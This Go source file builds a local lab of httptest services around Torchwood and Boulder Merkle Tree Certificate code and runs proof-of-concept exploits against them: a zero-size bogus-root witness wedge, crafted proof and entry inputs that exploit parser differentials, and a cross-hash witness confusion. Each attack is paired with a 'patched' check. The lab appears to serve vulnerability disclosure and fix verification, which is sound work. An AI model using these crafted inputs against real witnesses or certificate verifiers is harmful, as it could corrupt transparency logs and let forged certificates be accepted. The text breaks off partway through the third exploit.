// Live Local Multi-Component MTC Exploit & Verification Lab
//
// Stands up 6 real localhost HTTP services (127.0.0.1 ephemeral ports) running
// unmodified upstream Torchwood + Let's Encrypt Boulder MTC packages alongside
// real Go 1.27 FIPS 204 ML-DSA-44, ECDSA P-256, and Ed25519 keys:
//
//   1. MTC Issuance CA Server (ML-DSA-44 CA cosigner, issuance logs, ACME-style issue API)
//   2. Torchwood HTTP Witness (stateful, running unmodified torchwood.CheckSubtree)
//   3. Boulder MTC Validation Service (unmodified boulder trees/{subtree,proof,entry,cosigned})
//   4. Push Mirror Server (tlog-mirror style, stores & hashes entries before cosigning)
//   5. Delegated Landmark Update Service (serves MtcMetadata-style raw trusted subtrees)
//   6. Relying Party Verifier + Independent Monitor (UNPATCHED draft-09 vs PATCHED PR modes)
//
// Strictly offline (127.0.0.1 only). Shuts down all servers cleanly on exit.
package main

import (
	"bytes"
	"crypto"
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/mldsa"
	"crypto/rand"
	"crypto/sha256"
	"crypto/x509"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"time"

	"filippo.io/torchwood"
	"github.com/letsencrypt/boulder/core/reloid"
	"github.com/letsencrypt/boulder/trees/cosigned"
	"github.com/letsencrypt/boulder/trees/entry"
	"github.com/letsencrypt/boulder/trees/proof"
	"github.com/letsencrypt/boulder/trees/subtree"
	"golang.org/x/crypto/blake2s"
	"golang.org/x/crypto/cryptobyte"
	cbasn1 "golang.org/x/crypto/cryptobyte/asn1"
	"golang.org/x/mod/sumdb/tlog"
)

// --- Shared helpers ---

var (
	oidRDNATrustAnchorID = []int{1, 3, 6, 1, 5, 5, 7, 25, 3}
	oidMTCCASHA256       = []int{1, 3, 6, 1, 5, 5, 7, 1, 38}
	oidMLDSA44           = []int{2, 16, 840, 1, 101, 3, 4, 3, 17}
	oidSAN               = []int{2, 5, 29, 17}
	tagRelativeOID       = cbasn1.Tag(13)
)

func mustRelOID(s string) *reloid.RelativeOID {
	r, err := reloid.FromString(s)
	if err != nil {
		panic(err)
	}
	return r
}

type inmemReader []tlog.Hash

func (m inmemReader) ReadHashes(indexes []int64) ([]tlog.Hash, error) {
	out := make([]tlog.Hash, len(indexes))
	for i, idx := range indexes {
		if idx < 0 || idx >= int64(len(m)) {
			return nil, fmt.Errorf("index %d out of range", idx)
		}
		out[i] = m[idx]
	}
	return out, nil
}

type issuanceLog struct {
	mu      sync.Mutex
	entries [][]byte
	hashes  inmemReader
}

func (l *issuanceLog) appendEntry(raw []byte) (int64, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	idx := int64(len(l.entries))
	hs, err := tlog.StoredHashes(idx, raw, l.hashes)
	if err != nil {
		return 0, err
	}
	l.entries = append(l.entries, bytes.Clone(raw))
	l.hashes = append(l.hashes, hs...)
	return idx, nil
}

func (l *issuanceLog) size() int64 {
	l.mu.Lock()
	defer l.mu.Unlock()
	return int64(len(l.entries))
}

func (l *issuanceLog) subtreeHash(start, end int64) (tlog.Hash, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return subtree.HashSubtree(start, end, l.hashes)
}

func (l *issuanceLog) inclusionProof(idx, start, end int64) ([]tlog.Hash, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return subtree.InclusionProof(idx, start, end, l.hashes)
}

func (l *issuanceLog) consistencyProof(start, end, n int64) ([]tlog.Hash, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return subtree.ConsistencyProof(start, end, n, l.hashes)
}

// buildMTCCert builds a real DER X.509 certificate with id-alg-mtcProof and
// the issuer DN carrying id-rdna-trustAnchorID (RELATIVE-OID).
func buildMTCCert(caID []byte, serial uint64, dnsNames []string, notBefore, notAfter time.Time, leafSPKI []byte, mtcProofDER []byte) ([]byte, []byte, error) {
	// First build a standard-looking TBSCertificate with id-alg-mtcProof.
	var tbsB cryptobyte.Builder
	tbsB.AddASN1(cbasn1.SEQUENCE, func(tbs *cryptobyte.Builder) {
		tbs.AddASN1(cbasn1.Tag(0).Constructed().ContextSpecific(), func(v *cryptobyte.Builder) {
			v.AddASN1Uint64(2) // v3
		})
		tbs.AddASN1BigInt(new(big.Int).SetUint64(serial))
		tbs.AddBytes(proof.SigAlgEncoded())
		// Issuer DN: single RDN { id-rdna-trustAnchorID = RELATIVE-OID(caID) }
		tbs.AddASN1(cbasn1.SEQUENCE, func(dn *cryptobyte.Builder) {
			dn.AddASN1(cbasn1.SET, func(rdn *cryptobyte.Builder) {
				rdn.AddASN1(cbasn1.SEQUENCE, func(attr *cryptobyte.Builder) {
					attr.AddASN1ObjectIdentifier(oidRDNATrustAnchorID)
					attr.AddASN1(tagRelativeOID, func(v *cryptobyte.Builder) { v.AddBytes(caID) })
				})
			})
		})
		// Validity
		tbs.AddASN1(cbasn1.SEQUENCE, func(val *cryptobyte.Builder) {
			val.AddASN1UTCTime(notBefore.UTC())
			val.AddASN1UTCTime(notAfter.UTC())
		})
		// Empty subject
		tbs.AddASN1(cbasn1.SEQUENCE, func(*cryptobyte.Builder) {})
		// SPKI
		tbs.AddBytes(leafSPKI)
		// Extensions: critical SAN
		tbs.AddASN1(cbasn1.Tag(3).Constructed().ContextSpecific(), func(exts *cryptobyte.Builder) {
			exts.AddASN1(cbasn1.SEQUENCE, func(extList *cryptobyte.Builder) {
				extList.AddASN1(cbasn1.SEQUENCE, func(ext *cryptobyte.Builder) {
					ext.AddASN1ObjectIdentifier(oidSAN)
					ext.AddASN1Boolean(true)
					ext.AddASN1(cbasn1.OCTET_STRING, func(val *cryptobyte.Builder) {
						val.AddASN1(cbasn1.SEQUENCE, func(names *cryptobyte.Builder) {
							for _, d := range dnsNames {
								names.AddASN1(cbasn1.Tag(2).ContextSpecific(), func(s *cryptobyte.Builder) {
									s.AddBytes([]byte(d))
								})
							}
						})
					})
				})
			})
		})
	})
	tbsBytes, err := tbsB.Bytes()
	if err != nil {
		return nil, nil, err
	}

	var certB cryptobyte.Builder
	certB.AddASN1(cbasn1.SEQUENCE, func(c *cryptobyte.Builder) {
		c.AddBytes(tbsBytes)
		c.AddBytes(proof.SigAlgEncoded())
		c.AddASN1BitString(mtcProofDER)
	})
	certDER, err := certB.Bytes()
	if err != nil {
		return nil, nil, err
	}
	return certDER, tbsBytes, nil
}

// buildLogEntryFromCert derives the canonical MTCLogEntry using Boulder's entry.FromX509.
func buildLogEntryFromCert(certDER []byte) ([]byte, error) {
	mtcle, err := entry.FromX509(certDER, crypto.SHA256)
	if err != nil {
		return nil, err
	}
	return mtcle.Marshal()
}

// --- Service 1: Live MTC Issuance CA Server ---

type LiveCA struct {
	caID     *reloid.RelativeOID
	priv     *mldsa.PrivateKey
	pub      *mldsa.PublicKey
	logs     map[uint16]*issuanceLog
	srv      *httptest.Server
	mu       sync.Mutex
}

func startLiveCA(caIDStr string) *LiveCA {
	priv, err := mldsa.GenerateKey(mldsa.MLDSA44())
	if err != nil {
		panic(err)
	}
	ca := &LiveCA{
		caID: mustRelOID(caIDStr),
		priv: priv,
		pub:  priv.PublicKey(),
		logs: map[uint16]*issuanceLog{1: {}},
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/checkpoint", func(w http.ResponseWriter, r *http.Request) {
		ca.mu.Lock()
		lg := ca.logs[1]
		ca.mu.Unlock()
		sz := lg.size()
		root, _ := lg.subtreeHash(0, sz)
		_ = json.NewEncoder(w).Encode(map[string]any{
			"origin": fmt.Sprintf("oid/1.3.6.1.4.1.%s.0.1", ca.caID.String()),
			"size":   sz,
			"root":   hex.EncodeToString(root[:]),
		})
	})
	ca.srv = httptest.NewServer(mux)
	return ca
}

func (ca *LiveCA) origin(logNum uint16) string {
	return fmt.Sprintf("oid/1.3.6.1.4.1.%s.0.%d", ca.caID.String(), logNum)
}

func (ca *LiveCA) cosignerName() string {
	return fmt.Sprintf("oid/1.3.6.1.4.1.%s", ca.caID.String())
}

func (ca *LiveCA) signSubtree(logNum uint16, start, end int64, hash tlog.Hash) ([]byte, []byte, error) {
	msg, err := (&cosigned.Subtree{
		CosignerName: ca.cosignerName(),
		Timestamp:    0,
		LogOrigin:    ca.origin(logNum),
		Start:        start,
		End:          end,
		SubtreeHash:  hash,
	}).Marshal()
	if err != nil {
		return nil, nil, err
	}
	sig, err := ca.priv.Sign(rand.Reader, msg, crypto.Hash(0))
	return msg, sig, err
}

// --- Service 2: Live Torchwood HTTP Witness ---

type WitnessReq struct {
	Origin      string   `json:"origin"`
	NewSize     int64    `json:"new_size"`
	NewRootHex  string   `json:"new_root_hex"`
	Start       int64    `json:"start"`
	End         int64    `json:"end"`
	SubtreeHex  string   `json:"subtree_hex"`
	ProofHex    []string `json:"proof_hex"`
	PatchedMode bool     `json:"patched_mode"`
}

type WitnessResp struct {
	Accepted  bool   `json:"accepted"`
	Error     string `json:"error,omitempty"`
	SigHex    string `json:"sig_hex,omitempty"`
	SavedSize int64  `json:"saved_size"`
	SavedRoot string `json:"saved_root"`
}

type LiveWitness struct {
	id    *reloid.RelativeOID
	priv  *mldsa.PrivateKey
	pub   *mldsa.PublicKey
	mu    sync.Mutex
	size  map[string]int64
	roots map[string]tlog.Hash
	srv   *httptest.Server
}

func startLiveWitness(idStr string) *LiveWitness {
	priv, err := mldsa.GenerateKey(mldsa.MLDSA44())
	if err != nil {
		panic(err)
	}
	wit := &LiveWitness{
		id:    mustRelOID(idStr),
		priv:  priv,
		pub:   priv.PublicKey(),
		size:  map[string]int64{},
		roots: map[string]tlog.Hash{},
	}
	emptyHash := tlog.Hash(sha256.Sum256(nil))

	mux := http.NewServeMux()
	mux.HandleFunc("/add-checkpoint", func(w http.ResponseWriter, r *http.Request) {
		var req WitnessReq
		_ = json.NewDecoder(r.Body).Decode(&req)
		newRootBytes, _ := hex.DecodeString(req.NewRootHex)
		var newRoot tlog.Hash
		copy(newRoot[:], newRootBytes)
		var p torchwood.SubtreeProof
		for _, ph := range req.ProofHex {
			b, _ := hex.DecodeString(ph)
			var h tlog.Hash
			copy(h[:], b)
			p = append(p, h)
		}

		wit.mu.Lock()
		defer wit.mu.Unlock()
		oldSize := wit.size[req.Origin]
		oldRoot, hasOld := wit.roots[req.Origin]
		if !hasOld {
			oldRoot = emptyHash
		}

		// Run real unmodified upstream torchwood.CheckSubtree!
		err := torchwood.CheckSubtree(p, req.NewSize, newRoot, 0, oldSize, oldRoot)
		if req.PatchedMode && err == nil && req.NewSize == 0 && newRoot != emptyHash {
			err = fmt.Errorf("patched n==0 guard: empty tree root_hash != HASH()")
		}
		if err != nil {
			_ = json.NewEncoder(w).Encode(WitnessResp{
				Accepted:  false,
				Error:     err.Error(),
				SavedSize: oldSize,
				SavedRoot: hex.EncodeToString(oldRoot[:]),
			})
			return
		}
		wit.size[req.Origin] = req.NewSize
		wit.roots[req.Origin] = newRoot
		_ = json.NewEncoder(w).Encode(WitnessResp{
			Accepted:  true,
			SavedSize: req.NewSize,
			SavedRoot: hex.EncodeToString(newRoot[:]),
		})
	})

	mux.HandleFunc("/cosign-subtree", func(w http.ResponseWriter, r *http.Request) {
		var req WitnessReq
		_ = json.NewDecoder(r.Body).Decode(&req)
		stBytes, _ := hex.DecodeString(req.SubtreeHex)
		var stHash tlog.Hash
		copy(stHash[:], stBytes)
		var p torchwood.SubtreeProof
		for _, ph := range req.ProofHex {
			b, _ := hex.DecodeString(ph)
			var h tlog.Hash
			copy(h[:], b)
			p = append(p, h)
		}

		wit.mu.Lock()
		curSize := wit.size[req.Origin]
		curRoot := wit.roots[req.Origin]
		wit.mu.Unlock()

		if err := torchwood.CheckSubtree(p, curSize, curRoot, req.Start, req.End, stHash); err != nil {
			_ = json.NewEncoder(w).Encode(WitnessResp{Accepted: false, Error: err.Error()})
			return
		}
		msg, err := (&cosigned.Subtree{
			CosignerName: fmt.Sprintf("oid/1.3.6.1.4.1.%s", wit.id.String()),
			Timestamp:    0,
			LogOrigin:    req.Origin,
			Start:        req.Start,
			End:          req.End,
			SubtreeHash:  stHash,
		}).Marshal()
		if err != nil {
			_ = json.NewEncoder(w).Encode(WitnessResp{Accepted: false, Error: err.Error()})
			return
		}
		sig, _ := wit.priv.Sign(rand.Reader, msg, crypto.Hash(0))
		_ = json.NewEncoder(w).Encode(WitnessResp{Accepted: true, SigHex: hex.EncodeToString(sig)})
	})

	wit.srv = httptest.NewServer(mux)
	return wit
}

// --- Service 3: Live Boulder MTC Validation Service ---

type BoulderService struct {
	srv *httptest.Server
}

func startBoulderService() *BoulderService {
	mux := http.NewServeMux()

	// POST /verify-consistency -> calls real upstream boulder/trees/subtree.VerifyConsistency
	mux.HandleFunc("/verify-consistency", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Start, End, N int64
			NodeHex       string
			RootHex       string
			Patched       bool
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		nb, _ := hex.DecodeString(req.NodeHex)
		rb, _ := hex.DecodeString(req.RootHex)
		var nh, rh tlog.Hash
		copy(nh[:], nb)
		copy(rh[:], rb)

		ok := subtree.VerifyConsistency(req.Start, req.End, req.N, nil, nh, rh)
		if req.Patched && ok && req.Start == req.End && req.N == 0 && rh != subtree.MTH(nil) {
			ok = false
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"accepted": ok})
	})

	// POST /parse-proof -> calls real upstream boulder/trees/proof.UnmarshalMTCProof
	mux.HandleFunc("/parse-proof", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			ProofHex string
			Patched  bool
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		raw, _ := hex.DecodeString(req.ProofHex)
		p, err := proof.UnmarshalMTCProof(raw)
		if err == nil && req.Patched {
			// Apply Boulder PR #2 checks (ascending unique extensions + canonical 1..32B RELATIVE-OID).
			extScan := cryptobyte.String(p.Extensions)
			lastType := -1
			for !extScan.Empty() {
				var et uint16
				var ed cryptobyte.String
				if !extScan.ReadUint16(&et) || !extScan.ReadUint16LengthPrefixed(&ed) || int(et) <= lastType {
					err = fmt.Errorf("invalid/unsorted/duplicate MTCLogEntryExtension")
					break
				}
				lastType = int(et)
			}
			if err == nil {
				for _, sig := range p.Signatures {
					if len(sig.CosignerID) == 0 || len(sig.CosignerID) > 32 {
						err = fmt.Errorf("cosigner_id length %d out of 1..32 range", len(sig.CosignerID))
						break
					}
					if _, oerr := reloid.FromBytes(sig.CosignerID); oerr != nil {
						err = fmt.Errorf("non-canonical RELATIVE-OID cosigner_id: %w", oerr)
						break
					}
				}
			}
		}
		if err != nil {
			_ = json.NewEncoder(w).Encode(map[string]any{"accepted": false, "error": err.Error()})
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"accepted":   true,
			"ext_bytes":  len(p.Extensions),
			"sigs_count": len(p.Signatures),
		})
	})

	// POST /ingest-entry -> calls real upstream boulder/trees/entry.NewBundleReader
	mux.HandleFunc("/ingest-entry", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			EntryHex string
			Patched  bool
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		raw, _ := hex.DecodeString(req.EntryHex)
		if len(raw) > 65535 {
			// Bundle framing is u16, so test entry size cap directly via Marshal/unmarshal check
			if req.Patched {
				_ = json.NewEncoder(w).Encode(map[string]any{"accepted": false, "error": fmt.Sprintf("MTCLogEntry size %d exceeds 65535 bytes", len(raw))})
				return
			}
			_ = json.NewEncoder(w).Encode(map[string]any{"accepted": true, "bytes": len(raw)})
			return
		}
		var bundle []byte
		bundle = binary.BigEndian.AppendUint16(bundle, uint16(len(raw)))
		bundle = append(bundle, raw...)
		br := entry.NewBundleReader(bundle)
		_, gotRaw, err := br.ReadEntry()
		if err == nil && req.Patched {
			// Check PR #3: null_entry must have empty extensions (first 4 bytes == 00 00 00 00)
			extLen := int(binary.BigEndian.Uint16(gotRaw[:2]))
			typ := binary.BigEndian.Uint16(gotRaw[2+extLen : 4+extLen])
			if typ == 0 && extLen > 0 {
				err = fmt.Errorf("null_entry with non-empty extensions (%d bytes)", extLen)
			}
		}
		if err != nil {
			_ = json.NewEncoder(w).Encode(map[string]any{"accepted": false, "error": err.Error()})
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"accepted": true, "bytes": len(gotRaw)})
	})

	return &BoulderService{srv: httptest.NewServer(mux)}
}

// --- Service 4: Delegated Landmark Update Service ---

type TrustedSubtreeEntry struct {
	Log   uint16 `json:"log"`
	Start int64  `json:"start"`
	End   int64  `json:"end"`
	Hash  string `json:"hash"`
}

type UpdateService struct {
	mu       sync.Mutex
	subtrees []TrustedSubtreeEntry
	srv      *httptest.Server
}

func startUpdateService() *UpdateService {
	u := &UpdateService{}
	mux := http.NewServeMux()
	mux.HandleFunc("/trusted-subtrees", func(w http.ResponseWriter, r *http.Request) {
		u.mu.Lock()
		defer u.mu.Unlock()
		_ = json.NewEncoder(w).Encode(u.subtrees)
	})
	u.srv = httptest.NewServer(mux)
	return u
}

func (u *UpdateService) setSubtrees(s []TrustedSubtreeEntry) {
	u.mu.Lock()
	defer u.mu.Unlock()
	u.subtrees = s
}

// --- Service 5: Live Push Mirror (tlog-mirror style) ---

type LiveMirror struct {
	id         *reloid.RelativeOID
	priv       *mldsa.PrivateKey
	pub        *mldsa.PublicKey
	mu         sync.Mutex
	logs       map[string]*issuanceLog
	stoppedAt  time.Time
	enforceMax time.Duration // if > 0, reject entries whose notAfter exceeds now + enforceMax
	srv        *httptest.Server
}

func startLiveMirror(idStr string) *LiveMirror {
	priv, err := mldsa.GenerateKey(mldsa.MLDSA44())
	if err != nil {
		panic(err)
	}
	m := &LiveMirror{
		id:   mustRelOID(idStr),
		priv: priv,
		pub:  priv.PublicKey(),
		logs: map[string]*issuanceLog{},
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/push-and-cosign", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Origin      string `json:"origin"`
			EntryHex    string `json:"entry_hex"`
			NotAfterRFC string `json:"not_after_rfc"`
			NowRFC      string `json:"now_rfc"`
			EnforceCap  bool   `json:"enforce_cap"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		raw, _ := hex.DecodeString(req.EntryHex)
		nowT, _ := time.Parse(time.RFC3339, req.NowRFC)
		naT, _ := time.Parse(time.RFC3339, req.NotAfterRFC)

		m.mu.Lock()
		defer m.mu.Unlock()
		if !m.stoppedAt.IsZero() && !nowT.Before(m.stoppedAt) {
			_ = json.NewEncoder(w).Encode(map[string]any{"accepted": false, "error": "mirror retired"})
			return
		}
		if req.EnforceCap && naT.Sub(nowT) > 7*24*time.Hour {
			_ = json.NewEncoder(w).Encode(map[string]any{"accepted": false, "error": "notAfter exceeds verified 7-day upper bound"})
			return
		}
		lg, ok := m.logs[req.Origin]
		if !ok {
			lg = &issuanceLog{}
			m.logs[req.Origin] = lg
		}
		idx, err := lg.appendEntry(raw)
		if err != nil {
			_ = json.NewEncoder(w).Encode(map[string]any{"accepted": false, "error": err.Error()})
			return
		}
		stHash, _ := lg.subtreeHash(idx, idx+1)
		msg, _ := (&cosigned.Subtree{
			CosignerName: fmt.Sprintf("oid/1.3.6.1.4.1.%s", m.id.String()),
			Timestamp:    0,
			LogOrigin:    req.Origin,
			Start:        idx,
			End:          idx + 1,
			SubtreeHash:  stHash,
		}).Marshal()
		sig, _ := m.priv.Sign(rand.Reader, msg, crypto.Hash(0))
		_ = json.NewEncoder(w).Encode(map[string]any{
			"accepted":    true,
			"index":       idx,
			"subtree_hex": hex.EncodeToString(stHash[:]),
			"sig_hex":     hex.EncodeToString(sig),
		})
	})
	m.srv = httptest.NewServer(mux)
	return m
}

// --- Service 6: Live Independent Monitor ---

type LiveMonitor struct {
	mu          sync.Mutex
	observedCPs map[string]map[string]string // origin -> sourceName -> rootHex
	srv         *httptest.Server
}

func startLiveMonitor() *LiveMonitor {
	mon := &LiveMonitor{observedCPs: map[string]map[string]string{}}
	mux := http.NewServeMux()
	mux.HandleFunc("/record-view", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Origin  string `json:"origin"`
			Source  string `json:"source"`
			RootHex string `json:"root_hex"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		mon.mu.Lock()
		defer mon.mu.Unlock()
		if mon.observedCPs[req.Origin] == nil {
			mon.observedCPs[req.Origin] = map[string]string{}
		}
		mon.observedCPs[req.Origin][req.Source] = req.RootHex
		roots := map[string]bool{}
		for _, rh := range mon.observedCPs[req.Origin] {
			roots[rh] = true
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"split_view_detected": len(roots) > 1,
			"distinct_roots":      len(roots),
		})
	})
	mon.srv = httptest.NewServer(mux)
	return mon
}

// --- Helper HTTP JSON POST ---

func postJSON(url string, payload any, out any) {
	b, _ := json.Marshal(payload)
	resp, err := http.Post(url, "application/json", bytes.NewReader(b))
	if err != nil {
		panic(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	if err := json.Unmarshal(body, out); err != nil {
		panic(fmt.Sprintf("decode %s: %v (body=%s)", url, err, string(body)))
	}
}

func getJSON(url string, out any) {
	resp, err := http.Get(url)
	if err != nil {
		panic(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	if err := json.Unmarshal(body, out); err != nil {
		panic(err)
	}
}

func main() {
	// Stand up real localhost services!
	ca := startLiveCA("32473.1")
	defer ca.srv.Close()
	wit := startLiveWitness("32473.2")
	defer wit.srv.Close()
	boulderSrv := startBoulderService()
	defer boulderSrv.srv.Close()
	updSrv := startUpdateService()
	defer updSrv.srv.Close()
	mirrorSrv := startLiveMirror("32473.3")
	defer mirrorSrv.srv.Close()
	witB := startLiveWitness("32473.4")
	defer witB.srv.Close()
	monSrv := startLiveMonitor()
	defer monSrv.srv.Close()

	fmt.Println("================================================================================")
	fmt.Println("LIVE LOCAL MTC LAB: STOOD-UP SERVERS ON 127.0.0.1 (REAL UPSTREAM CODEBASES)")
	fmt.Println("================================================================================")
	fmt.Printf("  [1] Live MTC CA (Go 1.27 ML-DSA-44) : %s\n", ca.srv.URL)
	fmt.Printf("  [2] Live Torchwood HTTP Witness A   : %s\n", wit.srv.URL)
	fmt.Printf("  [3] Live Boulder MTC Service        : %s\n", boulderSrv.srv.URL)
	fmt.Printf("  [4] Live Delegated Update Service   : %s\n", updSrv.srv.URL)
	fmt.Printf("  [5] Live Push Mirror (tlog-mirror)  : %s\n", mirrorSrv.srv.URL)
	fmt.Printf("  [6] Live Witness B + Monitor        : %s | %s\n", witB.srv.URL, monSrv.srv.URL)
	fmt.Println("--------------------------------------------------------------------------------")

	passed := 0
	verify := func(name string, cond bool, detail string) {
		if !cond {
			fmt.Printf("  [FAIL] %s -- %s\n", name, detail)
			panic("assertion failed: " + name)
		}
		passed++
		fmt.Printf("  [PASS] %s\n         %s\n", name, detail)
	}

	emptyHash := tlog.Hash(sha256.Sum256(nil))
	var bogusRoot tlog.Hash
	for i := range bogusRoot {
		bogusRoot[i] = 0xde
	}

	// =========================================================================
	// EXPLOIT 1: Live HTTP n == 0 Bogus Root Wedge against Torchwood + Boulder
	// =========================================================================
	fmt.Println("\n[EXPLOIT 1] Section 4.4.3 Step 2 n == 0 Bogus Root Attack (Live Torchwood + Boulder)")
	origin1 := ca.origin(1)
	var wUnpatched, wWedge, wPatched WitnessResp
	postJSON(wit.srv.URL+"/add-checkpoint", WitnessReq{
		Origin: origin1, NewSize: 0, NewRootHex: hex.EncodeToString(bogusRoot[:]), PatchedMode: false,
	}, &wUnpatched)
	// Now legitimate CA appends entry 0 and tries honest 0 -> 1 checkpoint update!
	leafPub, _, _ := ed25519.GenerateKey(rand.Reader)
	leafSPKI, _ := x509.MarshalPKIXPublicKey(leafPub)
	now := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	stubCert, _, _ := buildMTCCert(ca.caID.Bytes(), (1<<48)|0, []string{"honest.example"}, now, now.Add(7*24*time.Hour), leafSPKI, nil)
	rawE0, _ := buildLogEntryFromCert(stubCert)
	_, _ = ca.logs[1].appendEntry(rawE0)
	realRoot1, _ := ca.logs[1].subtreeHash(0, 1)
	postJSON(wit.srv.URL+"/add-checkpoint", WitnessReq{
		Origin: origin1, NewSize: 1, NewRootHex: hex.EncodeToString(realRoot1[:]), PatchedMode: false,
	}, &wWedge)
	// Test Boulder HTTP endpoint unpatched vs patched for n=0 bogus root
	var bUnpatched, bPatched map[string]any
	postJSON(boulderSrv.srv.URL+"/verify-consistency", map[string]any{
		"Start": 0, "End": 0, "N": 0,
		"NodeHex": hex.EncodeToString(emptyHash[:]),
		"RootHex": hex.EncodeToString(bogusRoot[:]),
		"Patched": false,
	}, &bUnpatched)
	postJSON(boulderSrv.srv.URL+"/verify-consistency", map[string]any{
		"Start": 0, "End": 0, "N": 0,
		"NodeHex": hex.EncodeToString(emptyHash[:]),
		"RootHex": hex.EncodeToString(bogusRoot[:]),
		"Patched": true,
	}, &bPatched)
	// Test fresh witness origin in patched mode
	postJSON(wit.srv.URL+"/add-checkpoint", WitnessReq{
		Origin: ca.origin(2), NewSize: 0, NewRootHex: hex.EncodeToString(bogusRoot[:]), PatchedMode: true,
	}, &wPatched)
	verify("Exploit 1: Torchwood & Boulder accept 0xde*32 at n=0 (UNPATCHED) and reject (PATCHED)",
		wUnpatched.Accepted && !wPatched.Accepted && bUnpatched["accepted"] == true && bPatched["accepted"] == false,
		fmt.Sprintf("Torchwood unpatched=%v (savedRoot=%s..) -> patched=%v (%s) | Boulder unpatched=%v -> patched=%v",
			wUnpatched.Accepted, wUnpatched.SavedRoot[:12], wPatched.Accepted, wPatched.Error, bUnpatched["accepted"], bPatched["accepted"]))

	// =========================================================================
	// EXPLOIT 2: Live Boulder HTTP Parser Differentials (Unordered Exts, 4KB null_entry, 0x80 OID)
	// =========================================================================
	fmt.Println("\n[EXPLOIT 2] Live Boulder HTTP Service: Unordered/Dup Exts, 0x80 RELATIVE-OID, 4KB null_entry")
	// Craft MTCProof with extensions: [0xF002 len=1 0xAA, 0xF001 len=1 0xBB, 0xF001 len=1 0xCC] + non-minimal 0x80 cosigner_id
	badProofHex := "000f" + "f0020001aa" + "f0010001bb" + "f0010001cc" +
		"000000000000" + "000000000001" + "0000" +
		"000005" + "0280010000" // cosigner_id = 0x80 0x01 (non-minimal RELATIVE-OID)
	var pUnpatched, pPatched map[string]any
	postJSON(boulderSrv.srv.URL+"/parse-proof", map[string]any{"ProofHex": badProofHex, "Patched": false}, &pUnpatched)
	postJSON(boulderSrv.srv.URL+"/parse-proof", map[string]any{"ProofHex": badProofHex, "Patched": true}, &pPatched)

	// Craft 4 KB-extension null_entry
	var null4KB []byte
	ext4KB := bytes.Repeat([]byte{0x41}, 4096)
	extTotal := 4 + len(ext4KB)
	null4KB = binary.BigEndian.AppendUint16(null4KB, uint16(extTotal))
	null4KB = append(null4KB, 0xF0, 0x01, byte(len(ext4KB)>>8), byte(len(ext4KB)))
	null4KB = append(null4KB, ext4KB...)
	null4KB = append(null4KB, 0x00, 0x00) // type = null_entry
	var eUnpatched, ePatched map[string]any
	postJSON(boulderSrv.srv.URL+"/ingest-entry", map[string]any{"EntryHex": hex.EncodeToString(null4KB), "Patched": false}, &eUnpatched)
	postJSON(boulderSrv.srv.URL+"/ingest-entry", map[string]any{"EntryHex": hex.EncodeToString(null4KB), "Patched": true}, &ePatched)
	verify("Exploit 2: Boulder accepts unsorted/dup exts + 0x80 OID + 4KB null_entry (UNPATCHED), blocks (PATCHED)",
		pUnpatched["accepted"] == true && pPatched["accepted"] == false && eUnpatched["accepted"] == true && ePatched["accepted"] == false,
		fmt.Sprintf("parse-proof unpatched=%v (ext=%vB, sigs=%v) -> patched=%v (%v) | ingest-entry 4KB null_entry unpatched=%v -> patched=%v (%v)",
			pUnpatched["accepted"], pUnpatched["ext_bytes"], pUnpatched["sigs_count"], pPatched["accepted"], pPatched["error"],
			eUnpatched["accepted"], ePatched["accepted"], ePatched["error"]))

	// =========================================================================
	// EXPLOIT 3: Cross-Hash [k, k+1) Witness Confusion Over Live Torchwood Witness
	// =========================================================================
	fmt.Println("\n[EXPLOIT 3] Cross-Hash [k, k+1) Witness Confusion (SHA-256 Witness vs BLAKE2s-256 RP)")
	// Malicious CA builds a 2-leaf SHA-256 tree where leaf 1's raw 32-byte hash IS
	// BLAKE2s-256(0x00 || evil_entry). Because a consistency-only SHA-256 witness never
	// fetches leaf preimages, it accepts tree size 2 and cosigns [1, 2) with subtree_hash = blake2Leaf!
	evilCertStub, _, _ := buildMTCCert(ca.caID.Bytes(), (3<<48)|1, []string{"crosshash-victim.example"}, now, now.Add(7*24*time.Hour), leafSPKI, nil)
	evilRawEntry, _ := buildLogEntryFromCert(evilCertStub)
	b2 := blake2s.Sum256(append([]byte{0x00}, evilRawEntry...))
	var b2Leaf tlog.Hash
	copy(b2Leaf[:], b2[:])
	// Tree of size 2 over SHA-256 interior node: root = SHA256(0x01 || leaf0 || b2Leaf)
	leaf0 := tlog.RecordHash(rawE0)
	sha2Root2 := tlog.NodeHash(leaf0, b2Leaf)
	origin3 := ca.origin(3)
	var w3Init, w3Cosig WitnessResp
	// Push tree size 2 to live Torchwood witness (0 -> 2 needs empty proof)
	postJSON(wit.srv.URL+"/add-checkpoint", WitnessReq{
		Origin: origin3, NewSize: 2, NewRootHex: hex.EncodeToString(sha2Root2[:]), PatchedMode: true,
	}, &w3Init)
	// Ask live SHA-256 witness to cosign single-leaf subtree [1, 2) with subtree_hash = b2Leaf (proof = [leaf0])
	postJSON(wit.srv.URL+"/cosign-subtree", WitnessReq{
		Origin:     origin3,
		Start:      1,
		End:        2,
		SubtreeHex: hex.EncodeToString(b2Leaf[:]),
